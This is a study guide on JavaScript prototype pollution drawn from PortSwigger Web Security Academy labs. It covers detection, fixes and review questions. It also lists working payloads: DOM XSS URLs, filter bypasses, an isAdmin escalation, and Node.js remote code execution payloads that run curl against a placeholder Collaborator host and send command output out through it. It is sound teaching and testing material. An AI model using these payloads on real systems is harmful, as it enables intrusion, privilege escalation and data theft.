# Prototype pollution

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Prototype pollution*

Placeholders: `TARGET` is the vulnerable site, `EXPLOIT-SERVER` is a server you control and `COLLABORATOR` is your Burp Collaborator domain.

## Description

In JavaScript, objects inherit properties from another object, called the **prototype**. If you read `config.url` and `config` does not have it, JavaScript looks for it in `Object.prototype`, which is shared by almost all objects.

If an attacker manages to write in `Object.prototype`, **all objects** get that property unless they have their own.

An attack needs three elements:

| Element | What it is | Example |
| --- | --- | --- |
| Source | Input that lets you write in the prototype | URL, JSON, web messages |
| Gadget | Property the code reads without having defined it | `config.transport_url` |
| Sink | Dangerous function that the property reaches | `script.src`, `eval()`, `child_process` |

It usually comes from functions that **merge objects recursively** without filtering the keys.

| Where | Usual impact |
| --- | --- |
| Client | DOM XSS |
| Server (Node.js) | Privilege escalation, remote code execution, denial of service |

There are two ways to reach the prototype:

```text
obj.__proto__
obj.constructor.prototype
```

## How to detect it

### On the client

1. Try each source in the URL (query string and fragment):

```text
/?__proto__[foo]=bar
/?__proto__.foo=bar
/?constructor.prototype.foo=bar
/#__proto__[foo]=bar
```

2. In the console, `Object.prototype.foo` must return `"bar"`.
3. Look for gadgets with **DOM Invader** (turn on the prototype pollution option, then "Scan for gadgets").
4. Manually: pause the page at the start with `debugger`, and find where a property is read:

```javascript
Object.defineProperty(Object.prototype, 'transport_url', {
  get() { console.trace(); return 'polluted'; }
});
```

### On the server

**Caution:** the change remains until the Node process restarts and affects all users. It can bring down the application. Use only harmless properties.

| Technique | Payload in `__proto__` | What to observe |
| --- | --- | --- |
| Reflection | `"foo":"bar"` | `foo` appears in the JSON response |
| JSON spaces | `"json spaces":10` | The indentation changes (Raw tab). Express 4.17.3 and earlier |
| Status code | `"status":555` | After provoking an error (broken JSON), the error says 555. Use 400-599 |
| Charset | `"content-type":"application/json; charset=utf-7"` | `+AGYAbwBv-` is returned as `foo` |

"JSON spaces" is the safest: you can restore it by sending the original value.

The "Server-Side Prototype Pollution Scanner" extension automates these tests.

## How to fix or prevent it

1. Use an **allowlist** of keys when merging. Blocking only `__proto__` is not enough.
2. Freeze the prototype at the start: `Object.freeze(Object.prototype)`. Test it first: some libraries may fail.
3. Create option objects without a prototype: `Object.create(null)`.
4. Use `Map` and `Set`, reading with `get()` and `has()`.
5. Update the libraries that merge objects.
6. Fix the source even if you do not find a gadget: a new library may bring one.

Vulnerable:

```javascript
function merge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object') {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

Fixed:

```javascript
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);

function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue;
    const value = source[key];
    if (value && typeof value === 'object' && !Array.isArray(value)) {
      const own = Object.hasOwn(target, key) ? target[key] : null;
      target[key] = merge(own && typeof own === 'object' ? own : Object.create(null), value);
    } else {
      target[key] = value;
    }
  }
  return target;
}
```

In Node, `--disable-proto=delete` removes `__proto__`, but `constructor.prototype` still works.

## Techniques and payloads

### 1. DOM XSS through a configuration property

**When:** the code does something like this, without having defined the property:

```javascript
if (config.transport_url) {
  let script = document.createElement('script');
  script.src = config.transport_url;
  document.body.appendChild(script);
}
```

```text
/?__proto__[transport_url]=data:,alert(1);
```

If the code adds something at the end (`/example.js`), finish with `//` to comment it out.

Lab: DOM XSS via client-side prototype pollution (Practitioner)

### 2. Dot notation and adjusting the syntax

**When:** brackets do not work, and the gadget reaches `eval()`.

```text
/?__proto__.sequence=alert(1)-
```

**What is new:** the application adds a `1` at the end, and `alert(1)1` is not valid. With `-` it becomes `alert(1)-1`. If a payload arrives but does not run, put a breakpoint in the sink and look at the final value.

Lab: DOM XSS via an alternative prototype pollution vector (Practitioner)

### 3. Filter that is not recursive

**When:** the filter removes `__proto__` only once.

```text
/?__pro__proto__to__[foo]=bar
/?__pro__proto__to__.foo=bar
/?constconstructorructor[protoprototypetype][foo]=bar
```

Lab: Client-side prototype pollution via flawed sanitization (Practitioner)

### 4. Third-party libraries

**When:** the site's code has no gadgets, but it loads minified libraries. Use DOM Invader.

For example, with the fragment as the source, and a `hitCallback` gadget that reaches `setTimeout()`:

```html
<script>location = "https://TARGET/#__proto__[hitCallback]=alert%28document.domain%29"</script>
```

Lab: Client-side prototype pollution in third-party libraries (Practitioner)

### 5. Browser functions: defineProperty and fetch

**When:** the developer protects the property, but does not give it a value:

```javascript
Object.defineProperty(config, 'transport_url', { configurable: false, writable: false });
```

The options object also inherits. Pollute `value`:

```text
/?__proto__[value]=data:,alert(1);
```

The same with the options of `fetch()`, for example adding headers:

```text
/?__proto__[headers][x-username]=<img/src/onerror=alert(1)>
```

Lab: Client-side prototype pollution via browser APIs (Practitioner)

### 6. Privilege escalation on the server

**When:** a request updates your profile with JSON, and the response returns the user object.

**Identify:** the injected property appears in the response.

```json
{
  "address_line_1": "x",
  "__proto__": { "isAdmin": true }
}
```

It works only if the user object does not have its own `isAdmin`.

Lab: Privilege escalation via server-side prototype pollution (Practitioner)

### 7. Detect without reflection

**When:** the property does not appear, but there may be pollution.

1. Send broken JSON and note the `status` in the error.
2. Send it well formed, with:

```json
{ "__proto__": { "status": 555 } }
```

3. Break the JSON again. If the error now says 555, it is vulnerable.

Lab: Detecting server-side prototype pollution without polluted property reflection (Practitioner)

### 8. Avoid the filter with constructor

**When:** `__proto__` has no effect.

```json
{ "constructor": { "prototype": { "json spaces": 10 } } }
```

Lab: Bypassing flawed input filters for server-side prototype pollution (Practitioner)

### 9. RCE with execArgv

**When:** some function starts Node processes with `child_process.fork()`: maintenance tasks, conversions, reports.

`execArgv` contains the arguments of the new process, and `--eval` runs code:

```json
{
  "__proto__": {
    "execArgv": ["--eval=require('child_process').execSync('curl https://COLLABORATOR')"]
  }
}
```

Then **activate the function** that creates the process. To find it without knowing which one it is:

```json
{
  "__proto__": {
    "shell": "node",
    "NODE_OPTIONS": "--inspect=ID\"\".oastify\"\".com"
  }
}
```

Here `ID.oastify.com` is your Collaborator domain. Node removes the paired quotes, so the lookup goes to the real domain, while tools that only extract host names from text do not trigger it.

Lab: Remote code execution via server-side prototype pollution (Practitioner)

### 10. RCE with shell and input

**When:** the application uses `execSync()` or `execFileSync()`, which ignore `execArgv`.

`input` is sent to the standard input of the chosen `shell`. Vim accepts commands from there:

```json
{
  "__proto__": {
    "shell": "vim",
    "input": ":! id | curl -d @- https://COLLABORATOR\n"
  }
}
```

The final `\n` simulates pressing Enter. For long output or output with line breaks, add `| base64`.

Lab: Exfiltrating sensitive data via server-side prototype pollution (Expert)

## Beyond the Academy

Additions that do not come from the Academy.

### More sources to check

- Functions such as `set(obj, "a.b.c", value)`: try `__proto__.foo` as the path.
- Form and query parsers that accept `a[b][c]=1`.
- YAML, TOML or INI files, and configuration imports.
- Functions that clone or give default values to objects.

### Class pollution in Python

The same idea exists in Python, when a function merges data into object **attributes**:

```json
{ "__class__": { "__init__": { "__globals__": { "SECRET_KEY": "x" } } } }
```

### Review a dependency

```bash
npm audit
grep -rnE "for ?\((const|let|var) \w+ in " src/
```

And a quick test for a function:

```javascript
const payload = JSON.parse('{"__proto__":{"polluted":"yes"}}');
merge({}, payload);
console.log({}.polluted);
```

If it prints `yes`, it is vulnerable. Use `JSON.parse`: writing `{__proto__: ...}` directly does not create a key.

### Gadgets depend on the Node.js version

Recent versions protect some `child_process` calls. In a local test with Node.js 22.11, a polluted `shell` had no effect on `execSync()` or `execFileSync()`, and a polluted `execArgv` had no effect on `fork()`, with or without an options object. The payloads in blocks 9 and 10 work on older versions. A gadget that fails does not rule out the pollution.

### Safe testing on the server

- Ask for a test environment that can be restarted.
- Do not use names such as `toString`, `length` or `isAdmin` in a shared environment.
- When you finish, ask for a restart of the process.

### Avoiding false positives

- An injected property in the response may be a simple echo of the input, or mass assignment. For pollution, it must appear **in other objects** or in later requests that do not include it.
- On the client, finding a source without a gadget usually has low impact. Say so in the report.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why does <code>JSON.parse</code> with a <code>__proto__</code> key not cause pollution by itself?</summary>

It creates an own property called `__proto__` and leaves the prototype unchanged. The problem comes later, when a merge function reads that key and uses it in a normal assignment, which reaches `Object.prototype`.

</details>

<details>
<summary>How is pollution told apart from mass assignment?</summary>

Mass assignment changes one object. Pollution changes all objects that lack that property. The evidence is an effect in a different object or in a later request that does not contain the payload, such as the indentation of every JSON response.

</details>

<details>
<summary>Why is a filter for <code>__proto__</code> insufficient?</summary>

`constructor.prototype` reaches the same object, and a filter that removes the text once can be avoided by nesting it. Safer options are an allowlist of keys, and objects that do not inherit: `Map` or `Object.create(null)`.

</details>

<details>
<summary>The pollution is confirmed, but the known remote code execution payload fails. What does it mean?</summary>

Only that this gadget is not available. Gadgets depend on the versions of Node.js and the libraries, and on the options that the code sets explicitly. The source is still a vulnerability, and must be reported with the impact that was demonstrated.

</details>

## References

- [Widespread prototype pollution gadgets](https://portswigger.net/research/widespread-prototype-pollution-gadgets)
- [Server-side prototype pollution: Black-box detection without the DoS](https://portswigger.net/research/server-side-prototype-pollution)
